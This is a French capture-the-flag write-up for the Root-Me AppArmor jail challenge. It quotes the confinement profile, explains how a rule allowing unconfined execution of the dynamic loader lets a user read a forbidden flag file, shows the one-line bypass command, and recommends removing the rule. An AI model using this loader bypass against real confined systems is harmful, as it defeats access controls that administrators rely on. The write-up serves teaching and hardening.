# [Root-Me] App - Script — AppArmor - Jail Introduction

---

## 1. Analyse du code

```bash
#include <tunables/global>
profile docker_chall01 flags=(attach_disconnected,mediate_deleted) {
#include <abstractions/base>
network,
capability,
file,
umount,
signal (send,receive),
deny mount,
deny /sys/[^f]*/** wklx,
deny /sys/f[^s]*/** wklx,
deny /sys/fs/[^c]*/** wklx,
deny /sys/fs/c[^g]*/** wklx,
deny /sys/fs/cg[^r]*/** wklx,
deny /sys/firmware/** rwklx,
deny /sys/kernel/security/** rwklx,
deny @{PROC}/* w,   # deny write for all files directly in /proc (not in a subdir)
# deny write to files not in /proc/<number>/** or /proc/sys/**
deny @{PROC}/{[^1-9],[^1-9][^0-9],[^1-9s][^0-9y][^0-9s],[^1-9][^0-9][^0-9][^0-9]*}/** w,
deny @{PROC}/sys/[^k]** w,  # deny /proc/sys except /proc/sys/k* (effectively /proc/sys/kernel)
deny @{PROC}/sys/kernel/{?,??,[^s][^h][^m]**} w,  # deny everything except shm* in /proc/sys/kernel/
deny @{PROC}/sysrq-trigger rwklx,
deny @{PROC}/kcore rwklx,
/home/app-script-ch27/bash px -> bashprof1,
}
profile bashprof1 flags=(attach_disconnected,mediate_deleted) {
#include <abstractions/base>
#include <abstractions/bash>
network,
capability,
deny mount,
umount,
signal (send,receive),
deny /sys/[^f]*/** wklx,
deny /sys/f[^s]*/** wklx,
deny /sys/fs/[^c]*/** wklx,
deny /sys/fs/c[^g]*/** wklx,
deny /sys/fs/cg[^r]*/** wklx,
deny /sys/firmware/** rwklx,
deny /sys/kernel/security/** rwklx,
deny @{PROC}/* w,   # deny write for all files directly in /proc (not in a subdir)
# deny write to files not in /proc/<number>/** or /proc/sys/**
deny @{PROC}/{[^1-9],[^1-9][^0-9],[^1-9s][^0-9y][^0-9s],[^1-9][^0-9][^0-9][^0-9]*}/** w,
deny @{PROC}/sys/[^k]** w,  # deny /proc/sys except /proc/sys/k* (effectively /proc/sys/kernel)
deny @{PROC}/sys/kernel/{?,??,[^s][^h][^m]**} w,  # deny everything except shm* in /proc/sys/kernel/
deny @{PROC}/sysrq-trigger rwklx,
deny @{PROC}/kcore rwklx,
/ r,
/** mrwlk,
/bin/** ix,
/usr/bin/** ix,
/lib/x86_64-linux-gnu/ld-*.so mrUx,
deny /home/app-script-ch27/flag.txt r,
}
```

Le fichier est assez long, mais deux lignes attirent mon attention :

```bash
/lib/x86_64-linux-gnu/ld-*.so mrUx,
deny /home/app-script-ch27/flag.txt r,
```
La seconde ligne interdit la lecture du flag au sein du docker où l'on se trouve.
Mais la première permet d'utiliser un chargeur en dehors de ce même environnement grâce à 'mrUx' plus précisément 'Ux', et donc de contourner la règle.

m : autorise le mapping mémoire du fichier.

r : autorise la lecture du fichier.

U : exécute le programme sans appliquer de nouveau profil AppArmor (unconfined).

x : autorise l'exécution.

Honnêtement, j'ai pris du temps à comprendre le fichier était assez long.

---

## 2. Exploitation

```bash
app-script-ch27@933d299c9a70:~$ /lib/x86_64-linux-gnu/ld-2.27.so /bin/cat flag.txt
*******************
```
Ca a fonctionné, le flag est à nous.

---

## 4. Solution

Supprimer la règle : /lib/x86_64-linux-gnu/ld-*.so mrUx qui donne bien trop de droits à un utilisateur mal intentionné.

---
